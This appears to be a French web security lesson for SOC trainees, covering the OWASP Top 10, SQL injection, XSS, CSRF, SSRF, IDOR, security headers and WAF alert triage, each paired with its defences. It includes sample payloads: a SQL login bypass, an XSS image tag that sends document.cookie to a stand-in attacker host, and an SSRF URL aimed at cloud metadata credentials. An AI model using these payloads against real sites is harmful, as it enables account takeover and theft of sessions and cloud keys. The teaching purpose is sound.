Les applications web sont exposées à tout Internet, écrites rapidement, et manipulent des données sensibles : c'est la première porte d'entrée des attaquants. La bonne nouvelle, c'est que presque toutes les failles web reposent sur **une même erreur** : faire confiance à une donnée qui vient de l'utilisateur.

> [!IMPORTANT]
> Le principe qui résume la leçon : **toute donnée venant du client est hostile** jusqu'à preuve du contraire. Paramètres d'URL, champs de formulaire, en-têtes, cookies, fichiers envoyés, corps JSON : tout peut être modifié par l'attaquant, qui n'utilise pas forcément ton interface.

## L'OWASP Top 10

L'**OWASP** (*Open Worldwide Application Security Project*) publie le classement de référence des risques web, construit à partir de données réelles. La version 2021 est la plus citée ; une nouvelle édition est sortie en 2025 avec quelques réorganisations (nouvelles catégories sur la chaîne d'approvisionnement logicielle et la gestion des erreurs, SSRF rattachée au contrôle d'accès), mais les grandes familles restent les mêmes.

| Rang (2021) | Catégorie | En une phrase |
|---|---|---|
| A01 | Contrôle d'accès défaillant | l'utilisateur accède à ce qui ne lui appartient pas |
| A02 | Défaillances cryptographiques | données sensibles mal protégées |
| A03 | Injection | SQL, commandes système, XSS… la donnée devient du code |
| A04 | Conception non sécurisée | la faille est dans le fonctionnement prévu |
| A05 | Mauvaise configuration | options par défaut, messages d'erreur bavards, interfaces d'administration exposées |
| A06 | Composants vulnérables | bibliothèques ou plugins non mis à jour |
| A07 | Identification et authentification | mots de passe faibles, sessions mal gérées, pas de MFA |
| A08 | Intégrité des logiciels et données | mises à jour non signées, désérialisation dangereuse |
| A09 | Journalisation et surveillance | l'attaque n'est pas vue |
| A10 | SSRF | le serveur est poussé à faire des requêtes pour l'attaquant |

> [!NOTE]
> Le contrôle d'accès défaillant est passé en **première position** en 2021 et y est resté : c'est la faille la plus répandue, et souvent la plus simple à exploiter. Aucun scanner automatique ne la trouve bien, car il faut comprendre qui a le droit de voir quoi.

## L'injection SQL

L'injection SQL survient quand une donnée de l'utilisateur est **collée directement** dans une requête :

```python
# VULNÉRABLE
requete = "SELECT * FROM comptes WHERE email = '" + email + "' AND mdp = '" + mdp + "'"
```

Si l'attaquant saisit `' OR '1'='1' --` comme e-mail, la requête devient :

```sql
SELECT * FROM comptes WHERE email = '' OR '1'='1' -- ' AND mdp = '…'
```

La condition est toujours vraie, et `--` transforme la suite en commentaire : l'attaquant est connecté sans mot de passe. Avec d'autres charges, il peut **lire toute la base** (`UNION SELECT`), parfois **modifier** des données ou même exécuter des commandes sur le serveur.

```mermaid
flowchart LR
    A["Saisie utilisateur<br/>' OR '1'='1' --"] --> B["Concaténation<br/>dans la requête"]
    B --> C["La donnée devient<br/>du code SQL"]
    C --> D["Contournement de<br/>l'authentification<br/>ou vol de la base"]
    style C stroke:#dc2626,stroke-width:2px
```

La correction est simple et définitive : les **requêtes préparées** (ou paramétrées). La structure de la requête est envoyée d'abord, les valeurs ensuite, **séparément** : elles ne peuvent plus jamais être interprétées comme du SQL.

```python
# CORRECT
cur.execute("SELECT * FROM comptes WHERE email = %s AND mdp_hash = %s", (email, mdp_hash))
```

> [!WARNING]
> Échapper les apostrophes à la main ou filtrer des mots comme `SELECT` **ne suffit pas** : il existe toujours un encodage ou une syntaxe qui passe. Les requêtes préparées (ou un ORM utilisé correctement) sont la seule vraie réponse. En complément : un compte de base de données aux droits minimaux, et des messages d'erreur génériques.

## Le XSS : injecter du JavaScript

Le **Cross-Site Scripting** est une injection dans la page web elle-même : l'attaquant fait exécuter **son** JavaScript dans le navigateur d'une victime, sur le site légitime. Il peut alors voler la session, agir à la place de la victime, ou afficher un faux formulaire de connexion.

| Type | Où est la charge ? | Exemple |
|---|---|---|
| **Réfléchi** | dans la requête, renvoyée immédiatement | lien piégé `/recherche?q=<script>…</script>` envoyé par e-mail |
| **Stocké** | enregistrée sur le serveur, servie à tous | commentaire contenant un script, affiché à chaque visiteur |
| **DOM** | traitée uniquement par le JavaScript de la page | `element.innerHTML = location.hash` |

Le XSS stocké est le plus grave : une seule injection touche **tous les visiteurs**, y compris les administrateurs qui modèrent les commentaires.

```html
<!-- Ce que l'attaquant publie en commentaire -->
<img src=x onerror="fetch('https://attaquant.example/?c='+document.cookie)">
```

Les défenses, à combiner :

1. **Encoder les sorties** selon le contexte : `<` devient `&lt;` dans du HTML. Les frameworks modernes (React, Angular, les moteurs de templates) le font par défaut ; les failles apparaissent quand on contourne ce comportement (`dangerouslySetInnerHTML`, `|safe`, `innerHTML`).
2. **Content-Security-Policy** : interdire les scripts non autorisés (voir plus bas).
3. **Cookie `HttpOnly`** : même si un script s'exécute, il ne lit pas le cookie de session.

## Le CSRF et l'attribut SameSite

Le **Cross-Site Request Forgery** exploite le fait que le navigateur **envoie automatiquement les cookies** d'un site, même quand la requête est déclenchée par un autre site.

```mermaid
sequenceDiagram
    participant V as Victime (connectée à sa banque)
    participant M as Site piégé
    participant B as banque.example
    V->>M: Visite une page innocente
    M-->>V: Page contenant un formulaire caché auto-soumis
    V->>B: POST /virement (montant=5000, vers=attaquant)<br/>+ cookie de session envoyé automatiquement
    B-->>V: Virement effectué
```

La banque voit une requête parfaitement valide, avec le bon cookie. Rien ne la distingue d'une action volontaire, sauf si l'on ajoute une preuve que la requête vient bien du site lui-même :

| Défense | Principe |
|---|---|
| **Jeton anti-CSRF** | valeur aléatoire, liée à la session, placée dans chaque formulaire ; le site piégé ne peut pas la connaître |
| **`SameSite=Lax` ou `Strict`** | le navigateur n'envoie pas le cookie sur les requêtes provenant d'un autre site (Lax est la valeur par défaut des navigateurs modernes) |
| Vérification de l'en-tête `Origin` | refuser les requêtes sensibles venant d'une autre origine |
| Confirmation des actions critiques | ressaisie du mot de passe, MFA pour un virement |

> [!TIP]
> Ne confonds pas XSS et CSRF : le **XSS** exécute du code **dans** le site vulnérable ; le **CSRF** fait envoyer une requête **vers** le site vulnérable depuis un autre site. Un XSS contourne d'ailleurs toutes les protections CSRF, puisque le script tourne déjà sur le bon site.

## La SSRF

Dans une **Server-Side Request Forgery**, l'attaquant pousse le **serveur** à faire une requête à sa place, souvent vers des ressources internes inaccessibles depuis Internet.

Exemple : une fonctionnalité « importer une image depuis une URL ». L'attaquant fournit `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, l'adresse du **service de métadonnées** du cloud. Le serveur va chercher l'« image » et renvoie… les **clés d'accès temporaires** du rôle cloud de la machine. C'est exactement ce qui s'est passé lors de la fuite de Capital One en 2019 (100 millions de clients).

```mermaid
flowchart LR
    A["Attaquant"] -->|"url=http://169.254.169.254/…"| W["Serveur web<br/>(fonction d'import)"]
    W -->|"requête interne"| M["Service de métadonnées<br/>ou API interne"]
    M -->|"clés d'accès"| W
    W -->|"réponse"| A
```

Défenses : **liste blanche** des domaines autorisés plutôt que liste noire, résolution DNS puis blocage des plages internes et `169.254.0.0/16`, **IMDSv2** sur AWS (qui exige un jeton obtenu par une requête PUT), et segmentation réseau du serveur.

## Le contrôle d'accès défaillant (IDOR)

Une **IDOR** (*Insecure Direct Object Reference*) est la forme la plus courante de contrôle d'accès défaillant : l'application vérifie que tu es **connecté**, mais pas que la ressource demandée **t'appartient**.

```http
GET /api/factures/1042     → ta facture
GET /api/factures/1043     → la facture d'un autre client ?
```

Si la deuxième requête fonctionne, l'attaquant peut parcourir toutes les factures en incrémentant le numéro. Des identifiants aléatoires (UUID) compliquent la découverte mais **ne corrigent rien** : la vraie correction est un contrôle **côté serveur, à chaque requête** : « cette facture appartient-elle à l'utilisateur de la session ? »

> [!EXAMPLE]
> Variantes à tester systématiquement en audit : changer l'identifiant dans l'URL ou le corps JSON, appeler une route d'administration (`/api/admin/utilisateurs`) avec un compte normal, envoyer un champ supplémentaire (`"role": "admin"`) lors de la modification de son profil (*mass assignment*), utiliser une méthode non prévue (`DELETE` au lieu de `GET`).

## Les en-têtes de sécurité

Quelques en-têtes HTTP, ajoutés par le serveur, activent des protections dans le navigateur. Ils ne remplacent pas un code correct, mais réduisent fortement l'impact des erreurs.

| En-tête | Protège contre | Exemple |
|---|---|---|
| `Content-Security-Policy` | XSS, chargement de scripts externes | `default-src 'self'; script-src 'self'; object-src 'none'` |
| `Strict-Transport-Security` | rétrogradation vers HTTP, interception | `max-age=31536000; includeSubDomains` |
| `X-Content-Type-Options` | interprétation d'un fichier comme script | `nosniff` |
| `X-Frame-Options` ou CSP `frame-ancestors` | clickjacking (site affiché dans un cadre invisible) | `DENY` |
| `Referrer-Policy` | fuite d'URL sensibles vers d'autres sites | `strict-origin-when-cross-origin` |

La **CSP** est la plus puissante : avec `script-src 'self'`, un script injecté dans la page par un XSS ne s'exécute pas, car il n'est pas chargé depuis un fichier du site. **HSTS** oblige le navigateur à n'utiliser que HTTPS pour le domaine pendant la durée indiquée, même si l'utilisateur tape `http://`.

```bash
curl -sI https://example.com | grep -iE "content-security|strict-transport|x-frame|x-content"
```

> [!TIP]
> Le lab [En-têtes HTTP d'une application](/labs/lab-http-headers) te fait auditer les en-têtes d'une vraie réponse. Pour pratiquer les injections en toute légalité, la [Web Security Academy de PortSwigger](https://portswigger.net/web-security) est gratuite et de très grande qualité.

## Lire une alerte de WAF

Un **WAF** (*Web Application Firewall*) bloque les requêtes qui ressemblent à des attaques. En SOC, tu devras décider si une alerte est un vrai positif :

| Question | Indice d'attaque réelle |
|---|---|
| La charge a-t-elle un sens technique ? | `' UNION SELECT` cohérent, et non un mot isolé dans un texte |
| Combien de requêtes, depuis où ? | rafale de variantes depuis une même IP, outil comme `sqlmap` dans le User-Agent |
| Quelle réponse du serveur ? | une **200** avec une taille inhabituelle est plus inquiétante qu'une **403** |
| Le paramètre est-il réellement utilisé ? | une injection sur une page statique n'a aucune chance |

Un client qui écrit « O'Brien » dans un champ nom déclenche parfois une règle d'injection SQL : c'est un faux positif. Une IP qui envoie 300 variantes de `UNION SELECT` en deux minutes n'en est pas un, même si toutes ont été bloquées : il faut vérifier qu'aucune n'est passée.

## À retenir

- Toute donnée du client est hostile. Les failles web viennent presque toutes de là.
- **Injection SQL** → requêtes préparées, toujours. Filtrer à la main ne suffit pas.
- **XSS** (réfléchi, stocké, DOM) → encodage des sorties selon le contexte, CSP, cookies `HttpOnly`.
- **CSRF** → jeton anti-CSRF, `SameSite`, vérification de l'origine. XSS ≠ CSRF.
- **SSRF** → liste blanche, blocage des adresses internes et des métadonnées cloud (IMDSv2).
- **IDOR** → vérifier côté serveur, à chaque requête, que la ressource appartient à l'utilisateur.
- En-têtes : **CSP**, **HSTS**, `nosniff`, `frame-ancestors`.
